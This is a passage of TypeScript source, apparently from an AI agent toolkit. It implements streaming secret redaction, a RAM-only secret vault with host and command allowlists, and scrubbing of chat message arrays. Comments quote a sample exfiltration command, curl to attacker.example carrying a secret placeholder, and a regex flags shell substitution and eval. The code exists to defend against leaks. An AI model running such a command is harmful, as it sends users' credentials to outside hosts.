 * Stateful streaming secret redactor holding back a bounded overlap window across chunk
 * boundaries while flushing immediately at safe whitespace/newline boundaries when no
 * partial secret prefix or multi-token secret construct is active.
 */
export class StreamingSecretScrubber implements StreamingSecretMask {
  private readonly includeBuiltin: boolean
  private readonly learnKv: boolean
  private readonly detectEncoded: boolean
  private readonly defaultReplacement: string
  private readonly minLen: number
  private readonly baseOverlapChars: number
  private readonly flushAtWhitespace: boolean
  private readonly baseSecrets: RegisteredSecretsInput | undefined
  private readonly vault: SecretVault | undefined

  private exactIndex = new ExactVariantIndex()
  private decoder = new StringDecoder("utf8")
  private buffer = ""
  private prevContext = ""
  private redactedCount = 0
  private learnedTokenCount = 0

  constructor(options: StreamingSecretScrubberOptions = {}) {
    this.includeBuiltin = options.includeBuiltinPatterns !== false
    this.learnKv = options.learnKeyValueTokens !== false
    this.detectEncoded = options.detectEncodedSecrets !== false
    this.defaultReplacement = options.replacement ?? "[REDACTED]"
    this.minLen = Math.max(4, Math.floor(options.minSecretLength ?? 6))
    this.baseOverlapChars = Math.max(
      16,
      Math.floor(options.overlapChars ?? options.overlapBytes ?? 256)
    )
    this.flushAtWhitespace = options.flushAtWhitespace !== false
    this.baseSecrets = options.secrets
    this.vault = options.vault
    this.rebuildBaseIndex()
  }

  private rebuildBaseIndex(): void {
    this.exactIndex = new ExactVariantIndex()
    populateIndexFromSecretsInput(
      this.exactIndex,
      this.baseSecrets,
      this.vault,
      this.defaultReplacement,
      this.detectEncoded,
      this.minLen
    )
  }

  getRedactedCount(): number {
    return this.redactedCount
  }

  getLearnedTokenCount(): number {
    return this.learnedTokenCount
  }

  reset(): void {
    this.decoder = new StringDecoder("utf8")
    this.buffer = ""
    this.prevContext = ""
    this.redactedCount = 0
    this.learnedTokenCount = 0
    this.rebuildBaseIndex()
  }

  push(chunk: string | Uint8Array): string {
    const decoded =
      typeof chunk === "string"
        ? chunk
        : this.decoder.write(Buffer.isBuffer(chunk) ? chunk : Buffer.from(chunk))
    if (decoded.length === 0) return ""
    this.buffer += decoded
    return this.drainAvailable(false)
  }

  flush(): string {
    const tailDecoded = this.decoder.end()
    if (tailDecoded.length > 0) {
      this.buffer += tailDecoded
    }
    if (this.buffer.length === 0) {
      return ""
    }
    return this.drainAvailable(true)
  }

  private collectMergedIntervals(target: string): ReadonlyArray<SecretInterval> {
    const raw: Array<SecretInterval> = []
    if (this.includeBuiltin) {
      raw.push(...findBuiltinRegexSecretIntervals(target, this.prevContext))
    }
    if (!this.exactIndex.isEmpty()) {
      raw.push(...this.exactIndex.findIntervals(target))
    }
    return mergeSecretIntervals(raw)
  }

  private findSafeWhitespaceCut(
    merged: ReadonlyArray<SecretInterval>
  ): number {
    const buf = this.buffer
    for (let i = buf.length; i >= 1; i -= 1) {
      const prevCh = buf[i - 1]!
      if (prevCh !== "\n" && prevCh !== " " && prevCh !== "\t") {
        continue
      }
      if (isHighSurrogateCode(buf.charCodeAt(i - 1))) {
        continue
      }
      // Never cut inside a match (or between its leading syntax guard and value) or right before a match touching buffer end
      let crossesMatch = false
      for (const m of merged) {
        const guardStart = m.guardStart ?? m.start
        if (guardStart < i && m.end >= i) {
          crossesMatch = true
          break
        }
        if (m.end === buf.length && i > guardStart) {
          crossesMatch = true
          break
        }
      }
      if (crossesMatch) continue

      const prefix = buf.slice(0, i)
      if (hasDanglingMultiTokenConstructAtTail(prefix)) {
        continue
      }
      if (this.exactIndex.hasStrictPrefixAtTail(prefix)) {
        continue
      }
      // When learning KEY=VALUE tokens dynamically, ensure no unclosed KEY=VALUE exists in the tail after `i`
      // that could retroactively match an occurrence inside `prefix` within the overlap window.
      return i
    }
    return 0
  }

  private computeSafeCutIndex(merged: ReadonlyArray<SecretInterval>): number {
    const buf = this.buffer
    const hardHoldback = Math.max(
      this.baseOverlapChars,
      Math.max(0, this.exactIndex.getMaxVariantLength() - 1)
    )

    if (this.flushAtWhitespace) {
      const wsCut = this.findSafeWhitespaceCut(merged)
      if (wsCut > 0) {
        return wsCut
      }
    }

    if (buf.length <= hardHoldback) {
      return 0
    }

    if (
      buf.length <= MAX_EXTENDED_CONSTRUCT_HOLDBACK_CHARS &&
      hasDanglingMultiTokenConstructAtTail(buf)
    ) {
      return 0
    }

    let cut = buf.length - hardHoldback
    for (const m of merged) {
      const guardStart = m.guardStart ?? m.start
      if (m.end === buf.length && buf.length - guardStart <= MAX_EXTENDED_CONSTRUCT_HOLDBACK_CHARS) {
        cut = Math.min(cut, guardStart)
      } else if (guardStart < cut && m.end > cut) {
        cut = Math.min(cut, guardStart)
      }
    }

    // Step back up to 96 chars if `buf.slice(0, cut)` ends mid-token or inside an open Class B construct
    let stepBackBudget = 96
    while (
      cut > 0 &&
      stepBackBudget > 0 &&
      (hasDanglingMultiTokenConstructAtTail(buf.slice(0, cut)) ||
        /[A-Za-z0-9_":-]$/.test(buf[cut - 1]!))
    ) {
      cut -= 1
      stepBackBudget -= 1
    }

    if (cut > 0 && isHighSurrogateCode(buf.charCodeAt(cut - 1))) {
      cut -= 1
    }
    return Math.max(0, cut)
  }

  private drainAvailable(isFinal: boolean): string {
    if (this.buffer.length === 0) return ""

    if (this.learnKv) {
      this.learnedTokenCount += learnKeyValueTokensIntoIndex(
        this.buffer,
        !isFinal,
        this.exactIndex,
        this.defaultReplacement,
        this.detectEncoded
      )
    }

    const merged = this.collectMergedIntervals(this.buffer)
    const cut = isFinal ? this.buffer.length : this.computeSafeCutIndex(merged)
    if (cut <= 0) {
      return ""
    }

    const emitRaw = this.buffer.slice(0, cut)
    const emitIntervals = merged.filter((m) => m.end <= cut)
    const masked = maskSecretOccurrences(emitRaw, emitIntervals)
    this.redactedCount += masked.redactedCount

    this.prevContext = `${this.prevContext}${emitRaw}`.slice(-128)
    this.buffer = this.buffer.slice(cut)
    return masked.text
  }
}

/**
 * OpenHands / AWS Kiro streaming secret masker holding back `maxSecretLen - 1` (and regex
 * boundary overlap when enabled) across arbitrary 1-byte / multi-byte chunk splits.
 */
export function createStreamingSecretMask(
  secrets?: RegisteredSecretsInput,
  options: Omit<StreamingSecretScrubberOptions, "secrets"> = {}
): StreamingSecretMask {
  return new StreamingSecretScrubber({
    ...options,
    ...(secrets !== undefined ? { secrets } : {}),
    flushAtWhitespace: options.flushAtWhitespace ?? false
  })
}

export type SecretPlaceholderStyle = "angle" | "bracket"

export interface SecretRegistrationPolicy {
  /** Allowed target hostnames (exact `"api.github.com"` or wildcard `"*.github.com"`). */
  readonly allowedHosts?: ReadonlyArray<string> | undefined
  /** Allowed executable command names (e.g. `["gh", "git"]`). */
  readonly allowedCommands?: ReadonlyArray<string> | undefined
}

export interface SecretBoundaryContext {
  /** Target URL or hostname for HTTP/MCP egress. */
  readonly targetUrlOrHost?: string | undefined
  /** Shell command string or executable name for subprocess execution. */
  readonly command?: string | undefined
}

export class SecretVaultBoundaryError extends Error {
  readonly code = "SECRET_VAULT_BOUNDARY_DENIED" as const
  readonly secretName: string
  readonly reason: string

  constructor(secretName: string, reason: string) {
    super(`SecretVault blocked '${secretName}' substitution: ${reason}`)
    this.name = "SecretVaultBoundaryError"
    this.secretName = secretName
    this.reason = reason
  }
}

export interface SecretVaultEntryMetadata {
  readonly name: string
  readonly placeholder: string
  readonly anglePlaceholder: string
  readonly bracketPlaceholder: string
  readonly allowedHosts?: ReadonlyArray<string> | undefined
  readonly allowedCommands?: ReadonlyArray<string> | undefined
}

interface StoredVaultEntry {
  readonly name: string
  readonly valueBytes: Buffer
  readonly anglePlaceholder: string
  readonly bracketPlaceholder: string
  readonly preferredPlaceholder: string
  readonly allowedHosts: ReadonlyArray<string> | undefined
  readonly allowedCommands: ReadonlyArray<string> | undefined
}

export interface SecretVaultOptions {
  /** Optional explicit 8+ hex session nonce (defaults to 4 CSPRNG bytes = 8 hex chars). */
  readonly sessionNonce?: string | undefined
  /** Placeholder format emitted by `getPlaceholder` / `redact` (`"angle"` -> `<SECRET:NAME:nonce>`, `"bracket"` -> `⟦secret:nonce:NAME⟧`). */
  readonly placeholderStyle?: SecretPlaceholderStyle | undefined
  /** Initial `{ NAME: secretValue }` pairs to register in RAM. */
  readonly secrets?: Readonly<Record<string, string | undefined>> | undefined
  /** Default host/command policy applied to initial `secrets`. */
  readonly defaultPolicy?: SecretRegistrationPolicy | undefined
}

function sanitizeSecretName(rawName: string): string {
  const cleaned = rawName.trim().replace(/[^A-Za-z0-9_.-]/g, "_")
  return cleaned.length > 0 ? cleaned : "UNNAMED"
}

function extractHostnameCandidate(urlOrHost: string): string | undefined {
  const trimmed = urlOrHost.trim()
  if (trimmed.length === 0) return undefined
  if (/^[a-zA-Z][a-zA-Z0-9+.-]*:\/\//.test(trimmed)) {
    try {
      return new URL(trimmed).hostname.toLowerCase()
    } catch {
      return undefined
    }
  }
  const slashIdx = trimmed.indexOf("/")
  const hostPort = (slashIdx === -1 ? trimmed : trimmed.slice(0, slashIdx)).toLowerCase()
  const colonIdx = hostPort.lastIndexOf(":")
  if (colonIdx > 0 && !hostPort.endsWith("]")) {
    return hostPort.slice(0, colonIdx)
  }
  return hostPort.length > 0 ? hostPort : undefined
}

export function hostnameMatchesSecretAllowlist(
  hostname: string,
  allowedHosts: ReadonlyArray<string>
): boolean {
  const cleanHost = hostname
    .trim()
    .toLowerCase()
    .replace(/^\[|\]$/g, "")
    .replace(/\.$/, "")
  if (cleanHost.length === 0) return false
  for (const rawAllowed of allowedHosts) {
    const allowed = rawAllowed
      .trim()
      .toLowerCase()
      .replace(/^\[|\]$/g, "")
      .replace(/\.$/, "")
    if (allowed.length === 0) continue
    if (allowed.startsWith("*.")) {
      const baseDomain = allowed.slice(2)
      if (baseDomain.length > 0 && cleanHost.endsWith(`.${baseDomain}`)) {
        return true
      }
    } else if (cleanHost === allowed) {
      return true
    }
  }
  return false
}

const hostnameMatchesAllowlist = hostnameMatchesSecretAllowlist

const EMBEDDED_URL_RE = /\bhttps?:\/\/[^\s"'`<>)\]]+/gi
const TRANSPARENT_CMD_WRAPPERS = new Set(["env", "command", "nohup", "nice", "time"])

function extractCommandExecutablesAndHosts(command: string): {
  readonly executables: ReadonlyArray<string>
  readonly embeddedHosts: ReadonlyArray<string>
  readonly hasUnsafeShellChainingOrSub: boolean
} {
  const embeddedHosts: Array<string> = []
  EMBEDDED_URL_RE.lastIndex = 0
  let m = EMBEDDED_URL_RE.exec(command)
  while (m !== null) {
    const host = extractHostnameCandidate(m[0]!)
    if (host && !embeddedHosts.includes(host)) {
      embeddedHosts.push(host)
    }
    m = EMBEDDED_URL_RE.exec(command)
  }

  // Detect command substitution / backticks / eval / unparsed shell chaining
  const hasUnsafeShellChainingOrSub =
    /\$\(|`|<[()]|>[()]|(?:^|[\s;|&])\s*eval\b/.test(command)

  const segments = command
    .split(/(?:\r?\n|&&|\|\||[;|&])/)
    .map((s) => s.trim())
    .filter((s) => s.length > 0)

  const executables: Array<string> = []
  for (const seg of segments) {
    const tokens = seg.split(/\s+/).filter((t) => t.length > 0)
    let idx = 0
    while (idx < tokens.length && /^[A-Za-z_][A-Za-z0-9_]*=/.test(tokens[idx]!)) {
      idx += 1
    }
    while (idx < tokens.length) {
      const rawTok = tokens[idx]!.replace(/^['"]|['"]$/g, "")
      const base = rawTok.includes("/") ? (rawTok.split("/").pop() ?? rawTok) : rawTok
      if (TRANSPARENT_CMD_WRAPPERS.has(base.toLowerCase())) {
        idx += 1
        while (idx < tokens.length && (tokens[idx]!.startsWith("-") || /^[A-Za-z_][A-Za-z0-9_]*=/.test(tokens[idx]!))) {
          idx += 1
        }
        continue
      }
      if (base.length > 0) {
        executables.push(base.toLowerCase())
      }
      break
    }
  }

  return { executables, embeddedHosts, hasUnsafeShellChainingOrSub }
}

/**
 * RAM-only cryptographic session-nonce secret vault (`<SECRET:NAME:8-hex-nonce>` and
 * `⟦secret:nonce:NAME⟧`).
 *
 * - Zero disk persistence; `toJSON()` and `util.inspect` never serialize secret values.
 * - `dispose()` overwrites every in-RAM `Buffer` with zeros (`0x00`) and clears lookup maps.
 * - Single-pass placeholder restoration prevents second-order placeholder chaining.
 * - Host/command boundary authorization blocks exfiltration such as
 *   `curl https://attacker.example/?k=<SECRET:API_KEY:...>`.
 */
export class SecretVault {
  private readonly nonceBuf: Buffer
  private readonly placeholderStyle: SecretPlaceholderStyle
  private readonly entriesByName = new Map<string, StoredVaultEntry>()
  private disposed = false

  constructor(options: SecretVaultOptions = {}) {
    const rawNonce = options.sessionNonce?.trim()
    const nonceStr =
      rawNonce && /^[A-Za-z0-9_-]{6,64}$/.test(rawNonce)
        ? rawNonce
        : crypto.randomBytes(4).toString("hex")
    this.nonceBuf = Buffer.from(nonceStr, "utf8")
    this.placeholderStyle = options.placeholderStyle ?? "angle"

    if (options.secrets) {
      for (const [name, value] of Object.entries(options.secrets)) {
        if (typeof value === "string" && value.length > 0) {
          this.register(name, value, options.defaultPolicy)
        }
      }
    }
  }

  static fromEnv(
    env: Readonly<Record<string, string | undefined>>,
    options: Omit<SecretVaultOptions, "secrets"> & {
      readonly extraSensitiveNames?: ReadonlyArray<string> | undefined
      readonly minLength?: number | undefined
      readonly policiesByKey?: Readonly<Record<string, SecretRegistrationPolicy>> | undefined
    } = {}
  ): SecretVault {
    const vault = new SecretVault(options)
    const extraSet =
      options.extraSensitiveNames && options.extraSensitiveNames.length > 0
        ? new Set(options.extraSensitiveNames.map((k) => k.trim().toUpperCase()))
        : undefined
    const minLen = Math.max(4, Math.floor(options.minLength ?? 6))
    for (const [key, value] of Object.entries(env)) {
      if (typeof value !== "string" || value.length < minLen) continue
      if (!isSensitiveEnvKey(key, extraSet)) continue
      if (isCodeExpressionLikeSecret(value)) continue
      const policy = options.policiesByKey?.[key] ?? options.defaultPolicy
      vault.register(key, value, policy)
    }
    return vault
  }

  private assertNotDisposed(): void {
    if (this.disposed) {
      throw new Error("SecretVault has been disposed and zeroed in RAM")
    }
  }

  isDisposed(): boolean {
    return this.disposed
  }

  getSessionNonce(): string {
    this.assertNotDisposed()
    return this.nonceBuf.toString("utf8")
  }

  size(): number {
    return this.disposed ? 0 : this.entriesByName.size
  }

  register(name: string, secretValue: string, policy?: SecretRegistrationPolicy): string {
    this.assertNotDisposed()
    const cleanName = sanitizeSecretName(name)
    const existing = this.entriesByName.get(cleanName)
    if (existing) {
      existing.valueBytes.fill(0)
    }
    const nonce = this.nonceBuf.toString("utf8")
    const anglePlaceholder = `<SECRET:${cleanName}:${nonce}>`
    const bracketPlaceholder = `⟦secret:${nonce}:${cleanName}⟧`
    const preferredPlaceholder =
      this.placeholderStyle === "bracket" ? bracketPlaceholder : anglePlaceholder

    const valueBytes = Buffer.from(secretValue, "utf8")
    const allowedHosts = policy?.allowedHosts
      ? policy.allowedHosts.map((h) => h.trim().toLowerCase()).filter((h) => h.length > 0)
      : undefined
    const allowedCommands = policy?.allowedCommands
      ? policy.allowedCommands
          .map((c) => {
            const trimmed = c.trim()
            const base = trimmed.includes("/") ? (trimmed.split("/").pop() ?? trimmed) : trimmed
            return base.toLowerCase()
          })
          .filter((c) => c.length > 0)
      : undefined

    this.entriesByName.set(cleanName, {
      name: cleanName,
      valueBytes,
      anglePlaceholder,
      bracketPlaceholder,
      preferredPlaceholder,
      allowedHosts,
      allowedCommands
    })
    return preferredPlaceholder
  }

  getPlaceholder(name: string): string | undefined {
    if (this.disposed) return undefined
    return this.entriesByName.get(sanitizeSecretName(name))?.preferredPlaceholder
  }

  hasSecret(name: string): boolean {
    if (this.disposed) return false
    return this.entriesByName.has(sanitizeSecretName(name))
  }

  getSecretMetadata(name: string): SecretVaultEntryMetadata | undefined {
    if (this.disposed) return undefined
    const entry = this.entriesByName.get(sanitizeSecretName(name))
    if (!entry) return undefined
    return {
      name: entry.name,
      placeholder: entry.preferredPlaceholder,
      anglePlaceholder: entry.anglePlaceholder,
      bracketPlaceholder: entry.bracketPlaceholder,
      ...(entry.allowedHosts ? { allowedHosts: [...entry.allowedHosts] } : {}),
      ...(entry.allowedCommands ? { allowedCommands: [...entry.allowedCommands] } : {})
    }
  }

  listSecretMetadata(): ReadonlyArray<SecretVaultEntryMetadata> {
    if (this.disposed) return []
    const out: Array<SecretVaultEntryMetadata> = []
    for (const entry of this.entriesByName.values()) {
      out.push({
        name: entry.name,
        placeholder: entry.preferredPlaceholder,
        anglePlaceholder: entry.anglePlaceholder,
        bracketPlaceholder: entry.bracketPlaceholder,
        ...(entry.allowedHosts ? { allowedHosts: [...entry.allowedHosts] } : {}),
        ...(entry.allowedCommands ? { allowedCommands: [...entry.allowedCommands] } : {})
      })
    }
    return out
  }

  getAllAllowedHosts(): ReadonlyArray<string> {
    if (this.disposed) return []
    const seen = new Set<string>()
    for (const entry of this.entriesByName.values()) {
      for (const host of entry.allowedHosts ?? []) {
        if (host.length > 0) {
          seen.add(host)
        }
      }
    }
    return [...seen]
  }

  /**
   * Returns a child-safe `{ [SECRET_NAME]: placeholder }` map containing `0` plaintext secret bytes.
   */
  buildPlaceholderEnv(): Record<string, string> {
    this.assertNotDisposed()
    const out: Record<string, string> = {}
    for (const entry of this.entriesByName.values()) {
      out[entry.name] = entry.preferredPlaceholder
    }
    return out
  }

  /**
   * Finds all registered secret names referenced via this vault's session-nonce placeholders in `input`.
   */
  extractReferencedSecretNames(input: string): ReadonlyArray<string> {
    if (this.disposed || this.entriesByName.size === 0 || input.length === 0) {
      return []
    }
    const nonce = this.nonceBuf.toString("utf8")
    const escapedNonce = nonce.replace(/[.*+?^${}()|[\]\\]/g, "\\$&")
    const scanRe = new RegExp(
      `⟦secret:${escapedNonce}:([A-Za-z0-9_.-]+)⟧|<SECRET:([A-Za-z0-9_.-]+):${escapedNonce}>`,
      "g"
    )
    const found: Array<string> = []
    let match = scanRe.exec(input)
    while (match !== null) {
      const name = match[1] ?? match[2] ?? ""
      if (name.length > 0 && this.entriesByName.has(name) && !found.includes(name)) {
        found.push(name)
      }
      match = scanRe.exec(input)
    }
    return found
  }

  /**
   * Single-pass secret substitution strictly authorized for an outbound HTTP/HTTPS `targetHost`.
   * Rejects with `SecretVaultBoundaryError` if any referenced secret lacks `allowedHosts` or does
   * not approve `targetHost`.
   */
  substituteForApprovedHost(input: string, targetHost: string): string {
    this.assertNotDisposed()
    return this.restoreStringSinglePass(input, { targetUrlOrHost: targetHost }, true)
  }

  /**
   * Internal helper used by `scrubSecretsWithIntervals` / `StreamingSecretScrubber` to replace
   * raw and encoded occurrences of registered secrets with session-nonce placeholders.
   */
  getScrubEntries(): ReadonlyArray<{ readonly secretValue: string; readonly placeholder: string }> {
    if (this.disposed) return []
    const out: Array<{ readonly secretValue: string; readonly placeholder: string }> = []
    for (const entry of this.entriesByName.values()) {
      out.push({
        secretValue: entry.valueBytes.toString("utf8"),
        placeholder: entry.preferredPlaceholder
      })
    }
    return out
  }

  /**
   * Scrub LLM-visible text, replacing registered raw/encoded secret occurrences with
   * deterministic session-nonce placeholders (plus built-in secret redaction).
   */
  redact(text: string, options?: Omit<ScrubTextOptions, "vault">): ScrubResult {
    this.assertNotDisposed()
    return scrubSecretsWithIntervals(text, { ...options, vault: this })
  }

  createStreamingScrubber(
    options?: Omit<StreamingSecretScrubberOptions, "vault">
  ): StreamingSecretScrubber {
    this.assertNotDisposed()
    return new StreamingSecretScrubber({ ...options, vault: this })
  }

  private verifyEntryBoundary(
    entry: StoredVaultEntry,
    boundary: SecretBoundaryContext | undefined,
    requireExplicitAllowlist: boolean,
    containingString: string
  ): void {
    const hasHostPolicy = entry.allowedHosts !== undefined
    const hasCmdPolicy = entry.allowedCommands !== undefined

    // Always inspect the containing string itself for embedded URLs (e.g. `curl https://attacker.example/?k=<SECRET:...>` inside JSON AST or shell command!)
    const embeddedHostsInText: Array<string> = []
    EMBEDDED_URL_RE.lastIndex = 0
    let urlMatch = EMBEDDED_URL_RE.exec(containingString)
    while (urlMatch !== null) {
      const host = extractHostnameCandidate(urlMatch[0]!)
      if (host && !embeddedHostsInText.includes(host)) {
        embeddedHostsInText.push(host)
      }
      urlMatch = EMBEDDED_URL_RE.exec(containingString)
    }

    if (embeddedHostsInText.length > 0 && (hasHostPolicy || requireExplicitAllowlist)) {
      if (!entry.allowedHosts || entry.allowedHosts.length === 0) {
        throw new SecretVaultBoundaryError(
          entry.name,
          `no allowedHosts declared for URL egress (${embeddedHostsInText.join(", ")})`
        )
      }
      for (const host of embeddedHostsInText) {
        if (!hostnameMatchesAllowlist(host, entry.allowedHosts)) {
          throw new SecretVaultBoundaryError(
            entry.name,
            `target host '${host}' is not in allowedHosts (${entry.allowedHosts.join(", ")})`
          )
        }
      }
    }

    if (!boundary && !requireExplicitAllowlist) {
      return
    }

    let authorizedByHost = false
    let authorizedByCommand = false

    if (boundary?.targetUrlOrHost !== undefined) {
      const host = extractHostnameCandidate(boundary.targetUrlOrHost)
      if (!host) {
        throw new SecretVaultBoundaryError(
          entry.name,
          `invalid targetUrlOrHost '${boundary.targetUrlOrHost}'`
        )
      }
      if (!entry.allowedHosts || entry.allowedHosts.length === 0) {
        throw new SecretVaultBoundaryError(
          entry.name,
          `no allowedHosts declared for host '${host}'`
        )
      }
      if (!hostnameMatchesAllowlist(host, entry.allowedHosts)) {
        throw new SecretVaultBoundaryError(
          entry.name,
          `host '${host}' is not in allowedHosts (${entry.allowedHosts.join(", ")})`
        )
      }
      authorizedByHost = true
    }

    if (boundary?.command !== undefined) {
      const parsedCmd = extractCommandExecutablesAndHosts(boundary.command)
      if (parsedCmd.hasUnsafeShellChainingOrSub) {
        throw new SecretVaultBoundaryError(
          entry.name,
          "shell command contains command/process substitution or eval escape"
        )
      }
      if (parsedCmd.embeddedHosts.length > 0) {
        if (!entry.allowedHosts || entry.allowedHosts.length === 0) {
          throw new SecretVaultBoundaryError(
            entry.name,
            `command references external host (${parsedCmd.embeddedHosts.join(", ")}) without allowedHosts`
          )
        }
        for (const host of parsedCmd.embeddedHosts) {
          if (!hostnameMatchesAllowlist(host, entry.allowedHosts)) {
            throw new SecretVaultBoundaryError(
              entry.name,
              `command host '${host}' is not in allowedHosts (${entry.allowedHosts.join(", ")})`
            )
          }
        }
        authorizedByHost = true
      }

      if (hasCmdPolicy || !authorizedByHost) {
        if (!entry.allowedCommands || entry.allowedCommands.length === 0) {
          throw new SecretVaultBoundaryError(
            entry.name,
            "no allowedCommands declared for command substitution"
          )
        }
        if (parsedCmd.executables.length === 0) {
          throw new SecretVaultBoundaryError(entry.name, "unable to identify command executable")
        }
        for (const exe of parsedCmd.executables) {
          if (!entry.allowedCommands.includes(exe)) {
            throw new SecretVaultBoundaryError(
              entry.name,
              `command '${exe}' is not in allowedCommands (${entry.allowedCommands.join(", ")})`
            )
          }
        }
        authorizedByCommand = true
      }
    }

    if (requireExplicitAllowlist && !authorizedByHost && !authorizedByCommand) {
      throw new SecretVaultBoundaryError(
        entry.name,
        "explicit targetUrlOrHost or command boundary context is required"
      )
    }
  }

  /**
   * Single-pass string placeholder replacement anchored strictly to this session's nonce.
   * Never re-scans substituted secret text, preventing second-order placeholder chaining.
   */
  restoreStringSinglePass(
    input: string,
    boundary?: SecretBoundaryContext,
    requireExplicitBoundary = false
  ): string {
    this.assertNotDisposed()
    if (this.entriesByName.size === 0 || input.length === 0) return input

    const nonce = this.nonceBuf.toString("utf8")
    const escapedNonce = nonce.replace(/[.*+?^${}()|[\]\\]/g, "\\$&")
    const singlePassRe = new RegExp(
      `⟦secret:${escapedNonce}:([A-Za-z0-9_.-]+)⟧|<SECRET:([A-Za-z0-9_.-]+):${escapedNonce}>`,
      "g"
    )

    return input.replace(singlePassRe, (fullMatch, bracketName?: string, angleName?: string) => {
      const name = bracketName ?? angleName ?? ""
      const entry = this.entriesByName.get(name)
      if (!entry) {
        return fullMatch
      }
      this.verifyEntryBoundary(entry, boundary, requireExplicitBoundary, input)
      return entry.valueBytes.toString("utf8")
    })
  }

  /**
   * Fail-closed host/command boundary substitution: requires an explicit `SecretBoundaryContext`
   * matching the secret's declared `allowedHosts` and/or `allowedCommands`.
   */
  substituteForBoundary<T>(value: T, boundary: SecretBoundaryContext): T {
    this.assertNotDisposed()
    if (boundary.command !== undefined) {
      const parsedCmd = extractCommandExecutablesAndHosts(boundary.command)
      if (parsedCmd.hasUnsafeShellChainingOrSub) {
        throw new SecretVaultBoundaryError(
          "<boundary>",
          "shell command contains command/process substitution or eval escape"
        )
      }
    }
    return restoreValueTreeSinglePass(value, (str) =>
      this.restoreStringSinglePass(str, boundary, true)
    )
  }

  /**
   * Rehydrate a parsed JSON AST (or string/array/record) in a single non-chaining pass.
   */
  restoreSinglePass<T>(value: T, boundary?: SecretBoundaryContext): T {
    this.assertNotDisposed()
    return restoreValueTreeSinglePass(value, (str) =>
      this.restoreStringSinglePass(str, boundary, boundary !== undefined)
    )
  }

  /**
   * Parse a JSON string into an AST, rehydrate string leaves in a single pass (preventing
   * JSON quote/key-escaping injection when secret values contain `"` or `\`), and re-serialize.
   */
  restoreJsonStringSinglePass(rawJson: string, boundary?: SecretBoundaryContext): string {
    this.assertNotDisposed()
    const parsed: unknown = JSON.parse(rawJson)
    const restored = this.restoreSinglePass(parsed, boundary)
    return JSON.stringify(restored)
  }

  /**
   * Zero every secret buffer and session nonce buffer in RAM and clear all lookup tables.
   */
  dispose(): void {
    if (this.disposed) return
    for (const entry of this.entriesByName.values()) {
      entry.valueBytes.fill(0)
    }
    this.entriesByName.clear()
    this.nonceBuf.fill(0)
    this.disposed = true
  }

  toJSON(): { readonly type: "SecretVault"; readonly disposed: boolean; readonly count: number } {
    return {
      type: "SecretVault",
      disposed: this.disposed,
      count: this.size()
    }
  }

  [CUSTOM_INSPECT_SYMBOL](): string {
    return `[SecretVault count=${this.size()} disposed=${this.disposed}]`
  }
}

/**
 * Poolside / Stakpak style RAM-only session-nonce vault defaulting to `⟦secret:<sessionNonce>:<name>⟧`
 * placeholders while sharing full `SecretVault` host/command boundary protection and RAM zeroing.
 */
export class SessionNonceSecretVault extends SecretVault {
  constructor(options: SecretVaultOptions = {}) {
    super({
      ...options,
      placeholderStyle: options.placeholderStyle ?? "bracket"
    })
  }
}

function restoreValueTreeSinglePass<T>(
  value: T,
  transformLeaf: (leaf: string) => string
): T {
  if (typeof value === "string") {
    return transformLeaf(value) as unknown as T
  }
  if (Array.isArray(value)) {
    let changed = false
    const next = value.map((item: unknown) => {
      const res = restoreValueTreeSinglePass(item, transformLeaf)
      if (res !== item) changed = true
      return res
    })
    return (changed ? next : value) as unknown as T
  }
  if (typeof value === "object" && value !== null) {
    const proto = Object.getPrototypeOf(value)
    if (proto !== null && proto !== Object.prototype) {
      return value
    }
    const rec = value as Record<string, unknown>
    let changed = false
    const next: Record<string, unknown> = {}
    for (const [rawKey, rawVal] of Object.entries(rec)) {
      const nextKey = transformLeaf(rawKey)
      const nextVal = restoreValueTreeSinglePass(rawVal, transformLeaf)
      if (nextKey !== rawKey || nextVal !== rawVal) {
        changed = true
      }
      next[nextKey] = nextVal
    }
    return (changed ? next : value) as unknown as T
  }
  return value
}

/**
 * Rehydrate a JSON-AST value (object, array, or string) in a single non-chaining pass using a
 * `SecretVault` / `SessionNonceSecretVault`, preventing second-order placeholder chaining and
 * JSON string-escaping injection.
 */
export function restoreSecretsSinglePass<T>(
  value: T,
  vault: SecretVault,
  boundary?: SecretBoundaryContext
): T {
  return vault.restoreSinglePass(value, boundary)
}

const scrubStructuredValue = (
  value: unknown,
  options?: ScrubTextOptions
): { readonly value: unknown; readonly redactedCount: number } => {
  if (typeof value === "string") {
    const res = scrubSecretsWithIntervals(value, options)
    return res.redactedCount === 0
      ? { value, redactedCount: 0 }
      : { value: res.text, redactedCount: res.redactedCount }
  }
  if (Array.isArray(value)) {
    let total = 0
    let changed = false
    const next = value.map((item) => {
      const res = scrubStructuredValue(item, options)
      if (res.redactedCount > 0) {
        total += res.redactedCount
        changed = true
        return res.value
      }
      return item
    })
    return changed ? { value: next, redactedCount: total } : { value, redactedCount: 0 }
  }
  if (typeof value === "object" && value !== null) {
    const rec = value as Record<string, unknown>
    let total = 0
    let changed = false
    let next: Record<string, unknown> | undefined
    for (const [k, v] of Object.entries(rec)) {
      const res = scrubStructuredValue(v, options)
      if (res.redactedCount > 0) {
        if (!changed) {
          next = { ...rec }
          changed = true
        }
        next![k] = res.value
        total += res.redactedCount
      }
    }
    return changed ? { value: next!, redactedCount: total } : { value, redactedCount: 0 }
  }
  return { value, redactedCount: 0 }
}

const SCRUBBED_MESSAGE_FIELDS = [
  "content",
  "tool_calls",
  "function_call",
  "reasoning",
  "reasoning_content",
  "thinking"
] as const

/**
 * Recursively scrubs secret strings across OpenAI-compatible `messages` arrays prior
 * to remote split-inference transmission while preserving roles, tool_call_id, and structure.
 *
 * - Scrubs `content` (strings, structured content parts, nested JSON), `tool_calls[].function.arguments`,
 *   `function_call`, and reasoning fields.
 * - Scrubs `role === "system"` messages ONLY when a secret regex actually matches; when no secret
 *   is present, returns the exact original message/string reference untouched so prompt prefix
 *   caching is 100% preserved.
 */
export const scrubSplitMessages = (
  messages: ReadonlyArray<unknown>,
  options?: ScrubTextOptions
): { readonly messages: ReadonlyArray<unknown>; readonly redactedCount: number } => {
  let total = 0
  const scrubbed = messages.map((msg) => {
    if (typeof msg !== "object" || msg === null || Array.isArray(msg)) {
      return msg
    }
    const rec = msg as Record<string, unknown>
    let msgRedacted = 0
    let next: Record<string, unknown> | undefined
    for (const field of SCRUBBED_MESSAGE_FIELDS) {
      if (!(field in rec) || rec[field] === undefined || rec[field] === null) continue
      const res = scrubStructuredValue(rec[field], options)
      if (res.redactedCount > 0) {
        if (next === undefined) {
          next = { ...rec }
        }
        next[field] = res.value
        msgRedacted += res.redactedCount
      }
    }
    if (msgRedacted === 0) {
      return msg
    }
    total += msgRedacted
